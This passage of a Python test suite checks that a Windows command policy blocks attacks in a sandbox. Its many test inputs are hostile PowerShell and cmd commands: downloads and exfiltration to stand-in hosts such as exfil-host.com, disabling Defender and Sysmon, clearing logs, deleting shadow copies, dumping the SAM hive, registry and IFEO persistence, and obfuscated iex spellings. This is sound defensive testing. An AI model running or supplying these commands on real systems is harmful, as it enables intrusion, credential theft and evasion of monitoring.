            "certutil -urlcache -split -f http://192.0.2.10/x C:\\visi-tmp\\x", "certutil.exe -verifyctl -f",
            "(New-Object Net.WebClient).DownloadString('http://192.0.2.10/')",
            "$w = New-Object ('Net.Web'+'Client')", "New-Object System.Net.WebClient",
            "[System.Net.Sockets.TcpClient]::new('192.0.2.10', 80)", "[Net.Http.HttpClient]::new()",
            "ssh lab@192.0.2.10", "scp x lab@192.0.2.10:", "sftp lab@192.0.2.10", "ftp 192.0.2.10",
            "tftp -i 192.0.2.10 GET x",
        ])

    def test_probes_and_remote(self):
        self.assertAllDenied([
            "Test-NetConnection 192.0.2.10 -Port 80", "tnc 192.0.2.10", "Resolve-DnsName pool.example.com",
            "nslookup pool.invalid", "ping 192.0.2.10", "Test-Connection 192.0.2.10",
            "Invoke-Command -ScriptBlock { whoami }", "icm { whoami }", "New-PSSession -ComputerName h.invalid",
            "Enter-PSSession -ComputerName host.invalid", "Get-WmiObject Win32_Process -ComputerName host.invalid",
            "Get-Process -cn host.invalid",
        ])

    def test_unc_addresses_and_plumbing(self):
        self.assertAllDenied([
            "net use Z: \\\\fileserver\\share", "Get-Content \\\\fileserver\\share\\x.txt",
            "New-PSDrive -Name Z -PSProvider FileSystem -Root \\\\host\\s", "Write-Output //host/share/x",
        ], "network")
        self.assertAllDenied(["& C:\\visi-tmp\\x.exe 8.8.8.8", "Write-Output '10.0.0.1'", "Write-Output 3232235777"],
                             "ip")
        self.assertAllDenied(["Write-Output \"http://evil.com/x\"", "Write-Output x@evil.com"], "host")
        self.assertAllDenied(["Write-Output 10.66.0.5", "Get-ChildItem C:\\ProgramData\\visi",
                              "Get-Content \"$env:ProgramData\\visi\\visi-rec.ps1\"", "Write-Output LabRunner",
                              "Write-Output visi-detect"], "secret-ref")
        self.assertAllowed("Write-Output 'stratum+tcp://pool.invalid:3333 lab@192.0.2.10 127.0.0.1:8080'")


class WindowsHiddenCode(WindowsBase):
    def test_code_the_lint_cannot_see(self):
        self.assertAllDenied([
            "iex 'whoami'", "Invoke-Expression -Command 'whoami'", "[scriptblock]::Create('whoami')",
            "Add-Type -TypeDefinition 'public class X {}'", "Start-Job { whoami }", "Start-ThreadJob { whoami }",
            "Register-ObjectEvent -InputObject $x -EventName y -Action { whoami }",
            "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList whoami",
            "Invoke-CimMethod -ClassName Win32_Process -MethodName Create", "wmic process call create whoami",
            "schtasks /create /tn x /tr C:\\visi-tmp\\x.exe /sc once /st 00:00",
            "Register-ScheduledTask -TaskName x -Action $a", "New-ScheduledTaskAction -Execute x",
            "New-Service -Name x -BinaryPathName C:\\visi-tmp\\x.exe", "sc.exe create x binPath= C:\\visi-tmp\\x.exe",
            "mshta vbscript:Close(Execute(\"x\"))", "wscript C:\\visi-tmp\\x.vbs",
            "cscript //nologo C:\\visi-tmp\\x.js", "regsvr32 /s /n /u /i:http://192.0.2.10/x.sct scrobj.dll",
            "rundll32 url.dll,FileProtocolHandler calc", "rundll32 javascript:\"\\..\\mshtml,RunHTMLApplication \"",
            "msbuild C:\\visi-tmp\\x.proj", "installutil C:\\visi-tmp\\x.dll", "Invoke-Item C:\\visi-tmp\\x.exe",
            "[Reflection.Assembly]::Load($b)", "[System.Runtime.InteropServices.Marshal]::Copy($a, 0, $b, 1)",
            "[Activator]::CreateInstance([type]::GetTypeFromProgID('x'))", "New-Object -ComObject WScript.Shell",
            "Set-Alias x Invoke-Expression; x 'whoami'", "Import-Module C:\\visi-tmp\\x.psm1",
            "$ExecutionContext.InvokeCommand.InvokeScript('whoami')", "[int].Assembly.GetType('x')",
            "Get-Process | ForEach-Object { $_.Kill() }", "Get-Item . | % Delete", "class X { X() { } }",
            "using assembly C:\\visi-tmp\\x.dll", "& C:\\visi-tmp\\x.exe --% /c curl", "python -c \"print(1)\"",
        ])

    def test_scripts(self):
        self.assertAllDenied([
            "Set-Content C:\\visi-tmp\\a.ps1 -Value $x; & C:\\visi-tmp\\a.ps1", ". C:\\visi-tmp\\b.ps1",
            "& C:\\Windows\\System32\\x.ps1", "Set-Content C:\\visi-tmp\\a.ps1 -Value 'iex x'; & C:\\visi-tmp\\a.ps1",
            "Set-Content C:\\visi-tmp\\a.bat -Value 'curl http://192.0.2.10/'; cmd /c C:\\visi-tmp\\a.bat",
            "Set-Content C:\\visi-tmp\\a.ps1 -Value 'whoami'; powershell -File C:\\visi-tmp\\b.ps1",
            "Write-Output 'x' | Out-File C:\\visi-tmp\\s.ps1; powershell -File C:\\visi-tmp\\s.ps1",
            "New-Item -ItemType File -Path C:\\visi-tmp\\x.ps1 -Value 'iex y'; & C:\\visi-tmp\\x.ps1",
            "Start-Process C:\\visi-tmp\\x.txt", "& C:\\visi-tmp\\run.vbs",
        ])

    def test_nested_powershell(self):
        self.assertAllDenied([
            "powershell -enc ZQBjAGgAbwA=", "powershell -en ZQBj", "powershell -ec ZQBj", "powershell -EncodedC ZQBj",
            "powershell -e ZQBj", "powershell.exe /e ZQBj", "powershell \u2013e ZQBj", "pwsh -EncodedCommand ZQBj",
            "powershell -NoProfile", "powershell -Command -", "powershell -c \"iex 'x'\"",
            "powershell -Version 2 -c whoami", "powershell -NoExit -c whoami",
            "pwsh -Command \"Invoke-WebRequest http://192.0.2.10/\"", "cmd /c \"powershell -enc ZQBj\"",
            "Start-Process powershell -ArgumentList '-enc', 'ZQBj'",
            "Start-Process -FilePath powershell.exe -ArgumentList '-c', 'iex x'",
        ])
        self.assertAllowed("powershell -NoProfile -Command \"Get-Date | Out-Null\"")

    def test_cmd_bodies(self):
        self.assertAllDenied([
            "cmd /c \"curl http://192.0.2.10/\"", "cmd /c c^url http://192.0.2.10/",
            "cmd.exe /k \"certutil -urlcache -f http://192.0.2.10/x C:\\visi-tmp\\x\"", "cmd",
            "cmd /c \"for /f %i in (x) do whoami\"", "cmd /c \"set x=1 & whoami\"",
            "cmd /c \"%COMSPEC% /c curl http://192.0.2.10/\"", "cmd /c \"start /b curl http://192.0.2.10/\"",
            "cmd /c \"C:\\visi-tmp\\none.exe\"", "cmd /c start \"\" mshta x", "cmd /c \"(whoami)\"",
            "Start-Process -FilePath cmd.exe -ArgumentList '/c', 'curl http://192.0.2.10/'",
        ])

    def test_start_process(self):
        self.assertAllDenied([
            "Start-Process -FilePath curl.exe -ArgumentList 'http://192.0.2.10/'", "Start-Process mshta.exe",
            "Start-Process C:\\visi-tmp\\none.exe", "Start-Process notepad",
            "Start-Process -FilePath C:\\Windows\\System32\\whoami.exe -Credential $c",
        ])


class WindowsTamper(WindowsBase):
    def test_services_and_processes(self):
        self.assertAllDenied([
            "Stop-Service Sysmon64", "Stop-Service -Name sshd -Force",
            "Set-Service -Name Sysmon64 -StartupType Disabled", "Restart-Service EventLog", "Suspend-Service WinDefend",
            "sc.exe stop sysmon64", "sc.exe config sshd start= disabled", "sc.exe failure sysmon64 reset= 0",
            "sc.exe delete sysmon64", "net stop sysmon64", "Stop-Process -Name sysmon64 -Force",
            "Stop-Process -Name MsMpEng", "Stop-Process -Name sys*", "Get-Process sysmon64 | Stop-Process",
            "kill -Name sshd", "taskkill /f /im sysmon64.exe", "taskkill /pid 4", "(Get-Process sysmon64).Kill()",
            "Stop-Process -Id 1234", "if ($true) { Stop-Service sysmon64 }",
        ])

    def test_logging_defender_network_power(self):
        self.assertAllDenied([
            "sysmon64 -u", "C:\\Windows\\Sysmon64.exe -c C:\\visi-tmp\\x.xml", "fltmc unload SysmonDrv",
            "wevtutil cl Microsoft-Windows-Sysmon/Operational", "wevtutil sl Security /e:false",
            "Clear-EventLog -LogName System", "Remove-EventLog -LogName x",
            "Limit-EventLog -LogName System -MaximumSize 64KB", "New-EventLog -LogName x -Source y",
            "Write-EventLog -LogName Application -Source x -EventId 1 -Message x",
            "Set-MpPreference -DisableRealtimeMonitoring $true", "Add-MpPreference -ExclusionPath C:\\visi-tmp",
            "Remove-MpPreference -ExclusionPath C:\\x", "Set-NetFirewallProfile -Enabled False",
            "New-NetFirewallRule -DisplayName x -Direction Inbound -Action Allow",
            "netsh advfirewall set allprofiles state off",
            "netsh interface portproxy add v4tov4 listenport=1 connectaddress=192.0.2.10",
            "bcdedit /set testsigning on", "Disable-NetAdapter -Name Ethernet", "Rename-NetAdapter -Name a -NewName b",
            "New-NetIPAddress -IPAddress 192.0.2.5 -InterfaceIndex 1", "Set-NetIPAddress -IPAddress 192.0.2.5",
            "route add 0.0.0.0 mask 0.0.0.0 192.0.2.1",
            "New-NetRoute -DestinationPrefix 0.0.0.0/0 -NextHop 192.0.2.1", "Restart-Computer -Force",
            "Stop-Computer", "shutdown /r /t 0", "Format-Volume -DriveLetter D", "diskpart /s C:\\visi-tmp\\x.txt",
            "vssadmin delete shadows /all /quiet", "Clear-Disk -Number 1",
            "Remove-Partition -DiskNumber 1 -PartitionNumber 1", "Set-ExecutionPolicy Bypass",
        ])

    def test_accounts(self):
        self.assertAllDenied([
            "Set-LocalUser -Name labrunner -Password $p", "Remove-LocalUser -Name Administrator",
            "Disable-LocalUser Administrator", "net user Administrator newpass",
            "Add-LocalGroupMember -Group Administrators -Member victim", "New-LocalUser -Name visi-u -NoPassword",
            "New-LocalUser -Name hacker -NoPassword; Remove-LocalUser hacker",
        ])

    def test_protected_paths_and_registry(self):
        self.assertAllDenied([
            "icacls C:\\ProgramData\\ssh /grant Everyone:F",
            "takeown /f C:\\Windows\\System32\\winevt\\Logs\\Security.evtx", "Set-Acl -Path C:\\Windows -AclObject $a",
            "Set-Content -Path C:\\ProgramData\\ssh\\sshd_config -Value x",
            "Remove-Item -Recurse -Force C:\\Windows\\System32\\winevt", "Remove-Item C:\\Windows\\Sysmon64.exe",
            "Copy-Item C:\\visi-tmp\\x C:\\Windows\\System32\\drivers\\x.sys",
            "Set-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\Services\\SysmonDrv -Name Start -Value 4",
            "New-Item -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' -Force",
            "Set-Content -Path $env:USERPROFILE\\.ssh\\authorized_keys -Value x",
            "Set-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name x -Value y",
            "Set-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name visi-x -Value y",
            "New-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' -Name Userinit "
            "-Value x",
            "New-Item -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution "
            "Options\\visi-a.exe'",
            "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y",
            "reg save HKLM\\SAM C:\\visi-tmp\\s", "regedit /s C:\\visi-tmp\\x.reg", "$env:Path = 'C:\\visi-tmp'",
            "[Environment]::SetEnvironmentVariable('Path', 'C:\\visi-tmp')",
        ])


class WindowsWrites(WindowsBase):
    def test_writes_outside_scratch(self):
        self.assertAllDenied([
            "Set-Content C:\\Windows\\x.txt -Value x", "Set-Content C:\\Users\\Administrator\\x.txt -Value x",
            "Get-Process | Out-File -FilePath C:\\x.txt", "Get-Process > C:\\x.txt", "Get-Process >> D:\\x.txt",
            "Expand-Archive C:\\visi-tmp\\a.zip C:\\Windows\\x",
            "Compress-Archive -Path C:\\visi-tmp\\x -DestinationPath C:\\x.zip",
            "Get-Process | Export-Csv -Path C:\\x.csv", "[IO.File]::WriteAllText('C:\\Windows\\x.txt', 'x')",
            "[System.IO.File]::WriteAllText($p, 'x')", "Get-Process | Tee-Object -FilePath C:\\x.txt",
            "cmd /c \"echo x > C:\\Windows\\x.txt\"",
            "cmd /c \"copy C:\\Windows\\System32\\whoami.exe C:\\Windows\\x.exe\"", "cmd /c \"mkdir C:\\x\"",
            "xcopy C:\\visi-tmp\\x C:\\Windows\\x /e", "robocopy C:\\visi-tmp C:\\Windows\\x", "mkdir C:\\x",
            "md C:\\x", "New-Item -ItemType SymbolicLink -Path C:\\visi-tmp\\l -Target C:\\Windows",
            "${C:\\Windows\\x.txt} = 'x'", "Set-Content -Path C:\\ProgramData\\visi -Value x",
            "New-Item -Path Alias:\\x -Value iex", "Remove-Item Function:\\x",
        ])

    def test_remove_and_relative(self):
        self.assertAllDenied([
            "Remove-Item -Recurse -Force C:\\Users\\Public", "Remove-Item -Recurse -Force C:\\Users\\Public\\*",
            "Remove-Item -Recurse -Force $env:TEMP", "Remove-Item -Recurse -Force $x",
            "Remove-Item -Recurse -Force .\\x", "Set-Content x.txt -Value 1", "Get-Item -Path C:\\x | Remove-Item",
            "Remove-Item -Recurse C:\\ProgramData\\Microsoft", "Remove-Item -Recurse C:\\ProgramData\\SomeVendor",
            "Remove-Item -r C:\\Windows\\Temp", "Push-Location C:\\Windows; Set-Content x.txt -Value x",
            "$p = 'C:\\Windows'; Set-Content \"$p\\x.txt\" -Value x",
        ])

    def test_path_tricks(self):
        self.assertAllDenied([
            "Remove-Item -Path ${env:TEMP}\\..\\..\\..\\..\\Windows\\x",
            "Set-Content -Path \"C:\\visi-tmp\\..\\Windows\\x.txt\" -Value x",
            "Set-Content -Path C:/Windows/x.txt -Value x", "Set-Content -Path:C:\\Windows\\x.txt -Value x",
            "Set-Content -Pa C:\\Windows\\x.txt -Va x", "ri -Recurse -Force C:\\Users\\victim\\..\\labr*",
            "Set-Content -Path C:\\visi-tmp\\PROGRA~3\\x -Value 1",
            "Set-Content -LiteralPath FileSystem::C:\\Windows\\x -Value 1",
            "Set-Content -Path \\\\?\\C:\\Windows\\x -Value 1", "Set-Content -Path C:\\Windows. -Value 1",
        ])

    def test_copies_of_real_programs(self):
        for src, run in [("curl.exe", "& C:\\visi-tmp\\a.exe http://192.0.2.10/"),
                         ("certutil.exe", "& C:\\visi-tmp\\a.exe -urlcache -f http://192.0.2.10/x"),
                         ("WindowsPowerShell\\v1.0\\powershell.exe", "& C:\\visi-tmp\\a.exe -enc ZQBj"),
                         ("bitsadmin.exe", "& C:\\visi-tmp\\a.exe /list"),
                         ("cmd.exe", "& C:\\visi-tmp\\a.exe /c curl http://192.0.2.10/"),
                         ("curl.exe", "Start-Process C:\\visi-tmp\\a.exe"), ("curl.exe", "cmd /c C:\\visi-tmp\\a.exe"),
                         ("notepad.exe", "& C:\\visi-tmp\\a.exe")]:
            with self.subTest(src=src, run=run):
                self.assertDenied(f"Copy-Item C:\\Windows\\System32\\{src} C:\\visi-tmp\\a.exe\n{run}")
        self.assertDenied("Expand-Archive C:\\visi-tmp\\a.zip C:\\visi-tmp\\a; & C:\\visi-tmp\\a\\x.exe", "hidden-code")
        self.assertDenied("& C:\\visi-tmp\\none.exe", "deny-command")


class WindowsSpellings(WindowsBase):
    def test_tricky_spellings(self):
        self.assertAllDenied([
            "I`EX 'x'", "IeX 'x'", "i''ex 'x'", "& ('i'+'ex') 'x'", ".( 'i'+'ex') 'x'",
            "& ([char]105+[char]101+[char]120) 'x'", "Microsoft.PowerShell.Utility\\Invoke-Expression 'x'",
            "$c = 'iex'; & $c 'x'", "$x = \"i\" + \"ex\"; & $x", "Set-Variable -Name x -Value 'iex'; & $x 'y'",
            "& $unknown", "&$x", "& $a[0]", "@'\niex 'x'\n'@ | Out-Null; iex 'y'", "<# comment #> iex 'x'",
            "Get-Process `\n  | iex", "Get-Process |\n  iex", "Write-Output \"$(iex 'whoami')\"",
            "Write-Output @{ a = (iex 'x') }", "foreach ($i in 1..2) { iex $i }", "function f { iex 'x' }; f",
            "Get-Process | . { process { iex $_ } }", "& { iex 'x' }", "Start-Sleep 1; exit; iex 'x'",
            "$x.'Invoke'()", "$x.$m()", "[type]::GetType('System.Net.WebClient')",
            "Get-Content C:\\visi-tmp\\x -Stream y | Invoke-Expression",
            "Invoke-Expression ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('aQBlAHgA')))",
            "& \"$env:SystemRoot\\System32\\curl.exe\" http://192.0.2.10/", "& \"${env:windir}\\System32\\curl.exe\"",
            "C`url http://192.0.2.10/", "Invoke-WebR`equest http://192.0.2.10/", "iwr\u00a0http://192.0.2.10/",
            "iex 'x' # trailing comment", "Write-Output 'x'; <#\n#> iex 'x'", "(iex 'x')", "$(iex 'x')",
        ])

    def test_comments_and_strings_do_not_run(self):
        # strings and comments are not commands; only the raw network and plumbing checks read them
        self.assertAllowed("# iex is denied, but this is a comment\nWrite-Output 'Invoke this later'")
        self.assertAllowed("Write-Output @'\nStop-Service sysmon64\n'@ | Out-Null")

    def test_parse_errors(self):
        for c in ["Write-Output 'unclosed", "Write-Output (", "Write-Output @'\nno end", "Get-Process }"]:
            with self.subTest(command=c):
                self.assertDenied(c, "parse")


STANDIN_P = ("New-Item -ItemType Directory -Force -Path C:\\visi-tmp\\p | Out-Null\n"
             "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\p\\{name}\n")
CLEANUP_P = "\nRemove-Item -Recurse -Force C:\\visi-tmp\\p"
IFEO = "HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\visi-a.exe"


class WindowsReviewBypasses(WindowsBase):
    """Bypasses found by reviewing the Windows policy; each must fail."""

    def test_wmi_ping_and_classes(self):
        self.assertAllDenied([
            "Get-WmiObject -Class Win32_PingStatus -Filter \"Address='exfil-host.com'\"",
            "$h = $env:COMPUTERNAME; Get-WmiObject Win32_PingStatus -Filter \"Address='$h.exfil-host.com'\"",
            "Get-CimInstance -ClassName Win32_PingStatus -Filter \"Address='secretdata.exfil-host.com'\"",
            "gwmi Win32_PingStatus -f \"Address='exfil-host.com'\"",
            "Get-WmiObject -Query \"SELECT * FROM Win32_PingStatus WHERE Address='exfil-host.com'\"",
            "Get-WmiObject Win32_Product", "gwmi Win32_Process -Namespace root\\default",
            "Get-CimInstance -ResourceUri http://schemas.invalid/x", "Get-WmiObject Win32_Process -AsJob",
            "Get-WmiObject $unknown",
            "(Get-WmiObject Win32_Service -Filter \"Name='x'\").StopService()",
            "gwmi Win32_OperatingSystem | % Reboot", "(gwmi Win32_OperatingSystem).Win32Shutdown(1)",
        ])
        self.assertAllowed("Get-CimInstance Win32_Process | Out-Null\n"
                           "Get-WmiObject -Query \"SELECT Name FROM Win32_Service\" | Out-Null\n"
                           "Get-WmiObject -Class Win32_OperatingSystem -Namespace root\\cimv2 | Out-Null")

    def test_unc_in_any_spelling(self):
        self.assertAllDenied([
            "[IO.File]::ReadAllText('\\/exfil-host.com\\share\\f.txt')",
            "findstr secret \\/exfil-host.com\\share\\x.txt", "certutil -hashfile \\/exfil-host.com\\share\\f.bin",
            "cmd /c \"type \\/exfil-host.com\\share\\f.txt\"", "cmd /c \"dir \\/exfil-host.com\\share\"",
            "sort.exe \\/exfil-host.com\\share\\f.txt", "comp \\/exfil-host.com\\share\\a C:\\Windows\\win.ini /M",
            "[IO.Directory]::GetFiles('/\\exfil-host.com\\share')", "[IO.File]::Exists('//exfil-host.com\\share\\f')",
            "Get-Item -LiteralPath '\\\\?\\UNC\\exfil-host.com\\share\\x'",
            "Get-ChildItem -LiteralPath '\\\\.\\UNC\\exfil-host.com\\share'",
            "Get-Content '\\??\\UNC\\host.invalid\\s\\x'", "Get-Item '\\\\?\\GLOBALROOT\\Device\\Mup\\host.invalid\\s'",
            "Get-ChildItem '\\/fe80--1.ipv6-literal.net\\c$'", "findstr /f:\\\\host.invalid\\s\\list x",
            "Get-Content \\\\localhost\\c$\\Windows\\win.ini",
        ], "network")

    def test_read_paths(self):
        self.assertAllDenied([
            "$p = ('\\' * 2) + 'exfil-host.com\\share'; Get-ChildItem $p",
            "$s = [char]92; Test-Path \"$s$s`exfil-host.com\\share\"",
            "$h = hostname; Test-Path ('\\/' + $h + '.exfil-host.com\\s')",
            "Copy-Item -Path '//exfil-host.com\\share\\f.txt' -Destination C:\\visi-tmp\\f.txt",
            "Expand-Archive -Path '//exfil-host.com\\share\\a.zip' -DestinationPath C:\\visi-tmp\\z",
            "Set-Location '//exfil-host.com\\share'", "Push-Location '/\\exfil-host.com\\share'",
            "Start-Process whoami -WorkingDirectory '//exfil-host.com\\share' -Wait",
            "Import-Csv '/\\exfil-host.com\\share\\x.csv'", "Import-Clixml '\\/exfil-host.com\\share\\x.xml'",
            "Select-String -Pattern x -Path '//exfil-host.com\\share\\x.txt'",
            "Get-FileHash '//exfil-host.com\\s\\x'", "Get-Acl '//exfil-host.com\\s\\x'",
            "Get-AuthenticodeSignature '//exfil-host.com\\s\\x'", "Get-WinEvent -Path '//exfil-host.com\\s\\x.evtx'",
            "Resolve-Path '//exfil-host.com\\s'", "Get-ChildItem \\\\192.0.2.20\\c$", "Set-Location $x",
            "Get-ChildItem -Name $p", "Get-ChildItem -Recurse $p", "[IO.File]::Exists($p)",
            "$p = 'C:\\x'; $p | Get-Item", "Write-Output $q | Test-Path", "Get-WinEvent -FilterHashtable @{Path=$p}",
            "cmd /c \"type \\\\192.0.2.20\\s\\f\"", "cmd /c \"copy \\\\192.0.2.20\\s\\f C:\\visi-tmp\\f\"",
            "findstr x \\\\192.0.2.20\\s\\f", "& \\\\192.0.2.20\\s\\x.exe",
        ], "network")
        self.assertAllowed("Get-ChildItem C:\\visi-tmp | Get-FileHash | Out-Null\n"
                           "Get-Content -Path C:\\Windows\\win.ini | Select-String foo | Out-Null\n"
                           "Select-String -Pattern $pat -Path C:\\Windows\\win.ini | Out-Null\n"
                           "Get-WinEvent -LogName Security -MaxEvents 1 | Out-Null")

    def test_remote_switches_with_a_dash(self):
        self.assertAllDenied([
            "tasklist -s exfil-host.com", "systeminfo -s exfil-host.com", "getmac -s exfil-host.com",
            "taskkill /im visi-none.exe -s exfil-host.com", "schtasks /query -s exfil-host.com",
            "quser -server:exfil-host.com", "tasklist \u2013s host.invalid", "driverquery /S host.invalid",
            "takeown /s host.invalid /f C:\\visi-tmp\\x",
        ], "network")
        self.assertAllDenied(["taskkill -pid 4", "taskkill -fi \"imagename eq sysmon64.exe\""], "tamper")

    def test_ipv6_and_ipv4_spellings(self):
        self.assertAllDenied([
            "Get-WmiObject Win32_Process -Filter \"Name='2606:4700:4700::1111'\"", "Write-Output '::ffff:808:808'",
            "Write-Output \"Address='010.010.010.010'\"", "Write-Output \"Address='134744072'\"",
            "Write-Output '::ffff:8.8.8.8'", "Write-Output '0300.0250.0.1'", "Write-Output [134744072]",
        ], "ip")
        self.assertAllowed("Write-Output '2001:db8::10 ::1 192.0.2.10 0300.0000.0002.0012 12:30:45'\n"
                           "[Environment]::MachineName | Out-Null")

    def test_get_cmdlets_are_listed(self):
        self.assertAllDenied([
            "Get-PackageProvider -Name NuGet -ForceBootstrap", "Get-Package", "Get-Certificate -Template x",
            "Get-WindowsUpdateLog", "Get-Help Get-Process -Online", "Get-InstalledModule", "Get-Credential",
            "Get-Foo",
        ], "deny-command")

    def test_sort_output(self):
        self.assertAllDenied([
            "Set-Content -Path C:\\visi-tmp\\in.txt -Value 'malicious'; & C:\\Windows\\System32\\sort.exe "
            "C:\\visi-tmp\\in.txt /O C:\\Windows\\System32\\drivers\\visi_x.sys; Remove-Item C:\\visi-tmp\\in.txt",
            "sort.exe C:\\visi-tmp\\in.txt /O C:\\ProgramData\\ssh\\administrators_authorized_keys",
            "cmd /c \"sort C:\\visi-tmp\\in.txt /o C:\\Windows\\visi_x.txt\"",
            "& C:\\Windows\\System32\\sort.exe /O C:\\Windows\\Sysmon\\config.xml C:\\visi-tmp\\in.txt",
            "sort.exe -o C:\\Windows\\x C:\\visi-tmp\\a", "sort.exe C:\\visi-tmp\\a /T C:\\Windows\\Temp",
            "sort.exe C:\\visi-tmp\\a /OUTPUT C:\\Windows\\x",
        ])
        self.assertAllowed("Set-Content -Path C:\\visi-tmp\\in.txt -Value 'b'\n"
                           "sort.exe C:\\visi-tmp\\in.txt /O C:\\visi-tmp\\out.txt\n"
                           "Remove-Item C:\\visi-tmp\\in.txt, C:\\visi-tmp\\out.txt")

    def test_copy_programs_and_acl_files(self):
        self.assertAllDenied([
            "icacls C:\\visi-tmp\\x /save C:\\Windows\\System32\\drivers\\evil.sys",
            "robocopy C:\\visi-tmp\\a C:\\visi-tmp\\b x.txt /log:C:\\Windows\\x.log",
            "robocopy C:\\visi-tmp\\a C:\\visi-tmp\\b /job:C:\\visi-tmp\\j.rcj",
            "robocopy C:\\Windows\\System32\\drivers C:\\visi-tmp\\b x.sys /mov",
            "robocopy C:\\visi-tmp\\a C:\\visi-tmp\\b ..\\..\\Windows\\x", "xcopy C:\\visi-tmp\\a C:\\Windows\\x\\ /y",
            STANDIN + "xcopy C:\\Windows\\System32\\curl.exe C:\\visi-tmp\\x\\ /y\n& C:\\visi-tmp\\x\\curl.exe" + CLEANUP,
            "robocopy C:\\Windows\\System32 C:\\visi-tmp\\r *.exe; & C:\\visi-tmp\\r\\whoami.exe",
        ])

    def test_registry_through_reg_exe(self):
        self.assertAllDenied([
            "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y /f",
            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v visi-upd /d y /f",
            "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /f",
            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /ve /d y /f",
            "reg add \\\\host.invalid\\HKLM\\Software\\visi-x /v a /d b", "reg import C:\\visi-tmp\\x.reg",
        ])

    def test_services(self):
        svc = STANDIN_P.format(name="svc.exe")
        self.assertAllDenied([
            svc + "New-Service -Name visi-svc -BinaryPathName C:\\visi-tmp\\p\\svc.exe | Out-Null" + CLEANUP_P,
            "New-Service -Name visi-svc -BinaryPathName C:\\Windows\\System32\\cmd.exe; sc.exe delete visi-svc",
            "New-Service -Name svc -BinaryPathName C:\\visi-tmp\\x.exe", "New-Service -Name visi-s -BinaryPathName $x",
            svc + "sc.exe create visi-k binPath= C:\\visi-tmp\\p\\svc.exe type= kernel; sc.exe delete visi-k" + CLEANUP_P,
            svc + "sc.exe create visi-k binPath= C:\\visi-tmp\\p\\svc.exe obj= LocalSystem; sc.exe delete visi-k"
                  + CLEANUP_P,
            svc + "New-Service -Name visi-s -BinaryPathName C:\\visi-tmp\\p\\svc.exe -Credential $c; "
                  "sc.exe delete visi-s" + CLEANUP_P,
            svc + "New-Service -Name visi-s -BinaryPathName C:\\visi-tmp\\p\\svc.exe; sc.exe start visi-s; "
                  "sc.exe delete visi-s" + CLEANUP_P,
            "sc.exe delete visi-other", "sc.exe create x binPath= C:\\visi-tmp\\x.exe",
        ])

    def test_foreach_values_are_all_checked(self):
        self.assertAllDenied([
            "foreach ($n in 'a', 'C:\\Windows') { Set-Content -Path \"$n\\x.txt\" -Value 'data' }",
            "foreach ($i in 1..100) { Set-Content -Path \"C:\\Users\\victim\\Documents\\file$i.txt\" -Value 'x' }",
            "foreach ($f in (Get-ChildItem C:\\visi-tmp)) { Remove-Item $f }",
        ], "write")

    def test_env_and_short_names(self):
        self.assertAllDenied(["Remove-Item Env:\\Path", "Remove-Item Env:\\*", "New-Item -Path Env:\\ComSpec -Value x",
                              "Push-Location C:\\ProgramData; Copy-Item C:\\visi-tmp\\x MICROS~1; Pop-Location",
                              "Set-Content C:\\ProgramData\\MICROS~1\\x -Value 1"])
        self.assertAllDenied(["attrib +h C:\\Windows\\x", "attrib + C:\\Windows\\x"], "tamper")
        self.assertDenied("cmd /c \"whoami >nul 2>&1 & curl http://192.0.2.10/\"", "network")  # curl.exe, no timeout

    def test_standin_arguments_still_checked(self):
        p = STANDIN_P.format(name="powershell.exe")
        self.assertDenied(p + "& C:\\visi-tmp\\p\\powershell.exe -c \"$(Invoke-Expression 'x')\"" + CLEANUP_P)
        self.assertDenied(p + "& C:\\visi-tmp\\p\\powershell.exe 8.8.8.8" + CLEANUP_P, "ip")
        self.assertDenied(p + "& C:\\visi-tmp\\p\\powershell.exe \\\\evil.invalid.com\\s" + CLEANUP_P, "network")
        self.assertDenied("& C:\\visi-tmp\\none.exe -EncodedCommand SQBFAFgA", "hidden-code")
        self.assertDenied("Write-Output 'Net.WebClient'", "network")
        self.assertDenied("# Net.WebClient in a comment still fails\nGet-Date", "network")
        self.assertDenied("Write-Output 'Set-MpPreference'", "tamper")

    def test_found_while_fixing(self):
        """Holes found while fixing the review: FileInfo.Replace, a program chosen in an if, an IFEO Debugger
        that runs anything, a .NET profiler set in the environment, a DLL planted beside a stand-in."""
        self.assertAllDenied([
            "(Get-Item C:\\visi-tmp\\a).Replace('C:\\ProgramData\\ssh\\sshd_config', $null)",
            "if ($true) { Copy-Item C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe C:\\visi-tmp\\a.exe "
            "} else { Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\a.exe }\n& C:\\visi-tmp\\a.exe -enc x",
            "if ($true) { Set-Content C:\\visi-tmp\\a.ps1 -Value 'iex x' } else { Set-Content C:\\visi-tmp\\a.ps1 "
            "-Value 'whoami' }\n& C:\\visi-tmp\\a.ps1",
            STANDIN_P.format(name="visi-a.exe") + f"Set-ItemProperty -Path '{IFEO}' -Name Debugger "
            "-Value 'C:\\Windows\\System32\\cmd.exe /c whoami'\n& C:\\visi-tmp\\p\\visi-a.exe\n"
            f"Remove-Item -Path '{IFEO}' -Recurse" + CLEANUP_P,
            f"reg add \"{IFEO[:4]}{IFEO[5:]}\" /v Debugger /d \"cmd.exe /c whoami\" /f; reg delete "
            f"\"{IFEO[:4]}{IFEO[5:]}\" /f",
            "$env:COR_ENABLE_PROFILING = '1'", "New-Item -Path Env:\\COR_PROFILER_PATH -Value C:\\visi-tmp\\x.dll",
